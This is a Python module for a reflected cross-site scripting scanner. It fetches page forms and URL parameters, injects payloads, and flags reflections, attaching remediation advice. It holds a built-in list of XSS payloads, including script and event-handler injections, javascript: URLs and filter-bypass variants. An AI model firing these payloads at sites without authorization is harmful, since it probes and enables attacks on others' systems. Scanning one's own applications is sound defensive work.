import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs, urlunparse, urlencode
import os
import random
import time
import re
import html
from concurrent.futures import ThreadPoolExecutor

# XSS detection patterns - look for our injected payloads in the response
def check_xss_reflection(response_text, payload):
    """
    Check if the payload is reflected in the response without being properly encoded
    """
    # Escape special regex characters in the payload
    escaped_payload = re.escape(payload)
    
    # Create patterns to match the payload in the response
    # We need to account for partial encoding
    patterns = [
        # Exact match
        re.compile(escaped_payload, re.IGNORECASE),
        # Match with some HTML encoding (but not properly encoded)
        re.compile(escaped_payload.replace('\\<', '&lt;').replace('\\>', '&gt;'), re.IGNORECASE),
    ]
    
    # Check if the payload is reflected in the response
    for pattern in patterns:
        if pattern.search(response_text):
            return True
    
    # Check if our alert would execute (for script-based payloads)
    if '<script>' in payload.lower():
        script_content = payload.lower().split('<script>')[1].split('</script>')[0]
        if script_content in response_text.lower():
            return True
    
    # Check for event handler payloads
    if any(handler in payload.lower() for handler in ['onerror', 'onload', 'onclick', 'onmouseover']):
        # Extract the event handler
        for handler in ['onerror', 'onload', 'onclick', 'onmouseover']:
            if handler in payload.lower():
                # Extract the event handler content
                pattern = re.compile(f'{handler}=["\']([^"\']+)["\']', re.IGNORECASE)
                match = pattern.search(payload)
                if match and match.group(1) in response_text:
                    return True
    
    return False

def load_xss_payloads(custom_payloads=None):
    """
    Load XSS payloads from wordlist or use custom payloads
    """
    if custom_payloads and isinstance(custom_payloads, list) and len(custom_payloads) > 0:
        return custom_payloads
    
    xss_payloads = []
    wordlist_path = os.path.join(os.path.dirname(__file__), 'wordlists', 'xss.txt')
    
    if os.path.exists(wordlist_path):
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            xss_payloads = [line.strip() for line in f.readlines() if line.strip()]
    
    # If wordlist is too large, select a diverse subset
    if len(xss_payloads) > 50:
        # Ensure we have a mix of different types of payloads
        basic_payloads = [p for p in xss_payloads if len(p) < 30][:15]
        complex_payloads = [p for p in xss_payloads if len(p) >= 30]
        
        # Select a random sample from complex payloads
        if len(complex_payloads) > 35:
            complex_payloads = random.sample(complex_payloads, 35)
        
        xss_payloads = basic_payloads + complex_payloads
    
    # If still no payloads, use default ones
    if not xss_payloads:
        xss_payloads = [
            # Basic script alert payloads
            '<script>alert("XSS")</script>',
            '"><script>alert("XSS")</script>',
            "'><script>alert(\"XSS\")</script>",
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "'><script>alert(1)</script>",
            
            # Image-based XSS
            '<img src=x onerror=alert("XSS")>',
            '"><img src=x onerror=alert("XSS")>',
            "'><img src=x onerror=alert('XSS')>",
            '<img src=x onerror=alert(1)>',
            
            # SVG-based XSS
            '<svg onload=alert("XSS")>',
            '"><svg onload=alert("XSS")>',
            "'><svg onload=alert('XSS')>",
            
            # Body event handlers
            '<body onload=alert("XSS")>',
            '"><body onload=alert("XSS")>',
            
            # Input autofocus
            '<input autofocus onfocus=alert("XSS")>',
            '"><input autofocus onfocus=alert("XSS")>',
            
            # Iframe-based
            '<iframe src="javascript:alert(`XSS`)"></iframe>',
            '"><iframe src="javascript:alert(`XSS`)"></iframe>',
            
            # JavaScript protocol
            '<a href="javascript:alert(1)">Click me</a>',
            '"><a href="javascript:alert(1)">Click me</a>',
            
            # CSS-based XSS
            '<div style="background-image: url(javascript:alert(1))">',
            '"><div style="background-image: url(javascript:alert(1))">',
            
            # Encoded payloads
            '<img src="x" onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">',
            '"><img src="x" onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">',
            
            # DOM-based XSS
            '"><script>document.getElementById("demo").innerHTML = "XSS";</script>',
            
            # Bypass filters
            '<scr<script>ipt>alert(1)</scr</script>ipt>',
            '"><script>alert(String.fromCharCode(88,83,83))</script>',
            '<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))>',
            
            # Event handlers
            'onmouseover=alert(1)//',
            'onmouseover=alert(1) ',
            '" onmouseover=alert(1) "',
            "' onmouseover=alert(1) '",
            
            # No quotes
            '<img src=x onerror=alert(1)>',
            '"><img src=x onerror=alert(1)>',
            
            # Exotic payloads
            '<details open ontoggle=alert(1)>',
            '"><details open ontoggle=alert(1)>',
            '<marquee onstart=alert(1)>',
            '"><marquee onstart=alert(1)>'
        ]
    
    return xss_payloads

def test_xss_payload(url, method, data, headers=None, timeout=5):
    """
    Test a single XSS payload and check for signs of vulnerability
    """
    try:
        if method.lower() == "post":
            response = requests.post(url, data=data, headers=headers, timeout=timeout, allow_redirects=True)
        else:
            response = requests.get(url, params=data, headers=headers, timeout=timeout, allow_redirects=True)
        
        # Check for each payload in the data
        for field, value in data.items():
            if isinstance(value, str) and ('<' in value or '>' in value or 'alert' in value.lower()):
                # This is our XSS payload
                if check_xss_reflection(response.text, value):
                    return True, field, value, response.text
        
        return False, "", "", ""
    except Exception as e:
        return False, "", "", f"Error: {str(e)}"

def check_xss_vulnerability(url, form=None, custom_payloads=None, intensity="medium", request_delay=500):
    """
    Check for XSS vulnerabilities in a form or URL parameters
    
    Args:
        url (str): The target URL
        form (BeautifulSoup object, optional): The form to test
        custom_payloads (list, optional): Custom XSS payloads
        intensity (str): Attack intensity (low, medium, high)
        request_delay (int): Delay between requests in milliseconds
        
    Returns:
        list: List of detected vulnerabilities
    """
    vulnerabilities = []
    delay_seconds = request_delay / 1000.0  # Convert to seconds
    
    # Adjust number of payloads based on intensity
    max_payloads = {
        "low": 10,
        "medium": 25,
        "high": 50
    }.get(intensity.lower(), 25)
    
    # Load XSS payloads
    xss_payloads = load_xss_payloads(custom_payloads)
    
    # Limit payloads based on intensity
    if len(xss_payloads) > max_payloads:
        xss_payloads = random.sample(xss_payloads, max_payloads)
    
    try:
        if form:
            # Test form inputs
            form_details = get_form_details(form)
            
            form_action = form_details["action"]
            target_url = urljoin(url, form_action) if form_action else url
            
            # For each form input
            for input_field in form_details["inputs"]:
                # Skip submit buttons, hidden fields, and fields without names
                if input_field["type"] in ["submit", "button", "image", "hidden"] or not input_field.get("name"):
                    continue
                
                # For each XSS payload
                for payload in xss_payloads:
                    # Create data to submit
                    data = {}
                    for input_tag in form_details["inputs"]:
                        if input_tag["type"] not in ["submit", "button", "image"] and input_tag.get("name"):
                            if input_tag["name"] == input_field["name"]:
                                data[input_tag["name"]] = payload
                            else:
                                data[input_tag["name"]] = input_tag.get("value", "test")
                    
                    # Test the payload
                    is_vulnerable, field, used_payload, response_text = test_xss_payload(
                        target_url, form_details["method"], data
                    )
                    
                    if is_vulnerable:
                        vulnerabilities.append({
                            "severity": "High",
                            "description": f"XSS vulnerability found in {input_field['name']} field",
                            "location": f"{target_url} - {input_field['name']}",
                            "payload": used_payload,
                            "remediation": "Implement proper input validation and output encoding. Use Content-Security-Policy headers."
                        })
                        # Break after finding a vulnerability in this field
                        break
                    
                    # Add delay between requests
                    time.sleep(delay_seconds)
        
        # Also check URL parameters
        parsed_url = urlparse(url)
        query_params = parse_qs(parsed_url.query)
        
        if query_params:
            # For each parameter
            for param, values in query_params.items():
                # For each XSS payload
                for payload in xss_payloads:
                    # Create a copy of the query parameters
                    new_params = {k: v for k, v in query_params.items()}
                    
                    # Replace the parameter value with the payload
                    new_params[param] = [payload]
                    
                    # Encode the new query string
                    new_query = urlencode(new_params, doseq=True)
                    
                    # Create the new URL
                    new_url_parts = list(parsed_url)
                    new_url_parts[4] = new_query
                    new_url = urlunparse(new_url_parts)
                    
                    # Test the payload
                    is_vulnerable, field, used_payload, response_text = test_xss_payload(
                        new_url, "get", new_params
                    )
                    
                    if is_vulnerable:
                        vulnerabilities.append({
                            "severity": "High",
                            "description": f"URL-based XSS vulnerability found in {param} parameter",
                            "location": f"{url} - {param} parameter",
                            "payload": used_payload,
                            "remediation": "Implement proper input validation and output encoding. Use Content-Security-Policy headers."
                        })
                        # Break after finding a vulnerability in this parameter
                        break
                    
                    # Add delay between requests
                    time.sleep(delay_seconds)
    
    except Exception as e:
        print(f"Error in XSS check: {str(e)}")
        # Don't add simulated vulnerabilities - we want real results only
    
    return vulnerabilities

def check_url_xss_vulnerability(url, custom_payloads=None, intensity="medium", request_delay=500):
    """
    Check for XSS vulnerabilities in URL parameters
    
    Args:
        url (str): The target URL
        custom_payloads (list, optional): Custom XSS payloads
        intensity (str): Attack intensity (low, medium, high)
        request_delay (int): Delay between requests in milliseconds
        
    Returns:
        list: List of detected vulnerabilities
    """
    # This is a wrapper around the main function to maintain backward compatibility
    parsed_url = urlparse(url)
    query_params = parse_qs(parsed_url.query)
    
    if not query_params:
        return []
    
    return check_xss_vulnerability(url, None, custom_payloads, intensity, request_delay)

def get_form_details(form):
    """
    Extract details from a form element
    """
    details = {}
    
    # Get the form action (target url)
    action = form.get("action")
    details["action"] = action
    
    # Get the form method (POST, GET, etc.)
    method = form.get("method", "get").lower()
    details["method"] = method
    
    # Get all form inputs
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.get("type", "text")
        input_name = input_tag.get("name")
        input_value = input_tag.get("value", "")
        
        inputs.append({
            "type": input_type,
            "name": input_name,
            "value": input_value
        })
    
    # Add textarea fields
    for textarea in form.find_all("textarea"):
        textarea_name = textarea.get("name")
        textarea_value = textarea.get("value", "")
        
        inputs.append({
            "type": "textarea",
            "name": textarea_name,
            "value": textarea_value
        })
    
    # Add select fields
    for select in form.find_all("select"):
        select_name = select.get("name")
        select_type = "select"
        select_options = []
        
        # Add select options
        for option in select.find_all("option"):
            option_value = option.get("value")
            select_options.append(option_value)
        
        inputs.append({
            "type": select_type,
            "name": select_name,
            "values": select_options
        })
    
    details["inputs"] = inputs
    return details

def get_forms(url):
    """
    Extract all forms from a URL
    """
    try:
        response = requests.get(url, timeout=10)
        soup = BeautifulSoup(response.text, "html.parser")
        return soup.find_all("form")
    except Exception as e:
        print(f"Error getting forms from {url}: {str(e)}")
        return []
